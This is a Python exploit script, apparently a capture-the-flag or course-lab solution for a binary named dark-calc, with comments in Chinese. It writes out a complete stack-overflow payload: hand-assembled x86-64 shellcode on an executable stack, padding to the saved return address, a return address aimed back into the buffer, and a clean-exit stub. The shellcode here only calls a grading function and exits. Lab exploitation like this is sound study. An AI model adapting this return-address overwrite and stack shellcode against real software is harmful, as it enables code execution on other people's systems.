#!/usr/bin/env python3
"""任务二：栈空间执行（跳过 NX / ASLR 的假定，因为 dark-calc 的栈本身就是 RWX 且地址固定）

dark-calc 用 init_fixed_stack() 把栈 mmap 在 0x721000000000，权限 RWX，
input() 的缓冲区固定在 0x721000800fd0，所以可以把机器码直接写在栈上并跳过去执行。

shellcode：
    push 4 ; pop rdi        -> edi = 4
    mov eax, 0x401a87       -> grade_eval 的地址
    call rax                -> 打印 "Hope A will be your grade!"
    jmp  0x721000800ff0     -> 跳过 grade_eval 会覆盖的 4 字节局部变量区
  0x721000800ff0:
    mov eax, 60 ; xor edi, edi ; syscall   -> 干净退出
"""
import struct
import sys


def p64(value):
    return struct.pack("<Q", value)


BUF = 0x721000800FD0        # expression 缓冲区地址（固定，见 init_fixed_stack）
GRADE_EVAL = 0x401A87       # grade_eval(4)
STUB = BUF + 0x20           # 0x721000800ff0，退出代码放在这里

code = bytes([
    0x6A, 0x04,                     # push 4
    0x5F,                           # pop  rdi
    0xB8, 0x87, 0x1A, 0x40, 0x00,   # mov  eax, 0x401a87
    0xFF, 0xD0,                     # call rax   -> 返回地址落在 0x...fda
    0xEB, 0x14,                     # jmp  +0x14 -> 0x721000800ff0
])

payload = code + b"\x90" * (0x18 - len(code))       # 补到返回地址槽
payload += p64(BUF)                                  # 返回地址 -> 栈上 shellcode
payload += bytes([
    0xB8, 0x3C, 0x00, 0x00, 0x00,   # mov  eax, 60
    0x31, 0xFF,                     # xor  edi, edi
    0x0F, 0x05,                     # syscall
])
payload += b"\n"

sys.stdout.buffer.write(payload)
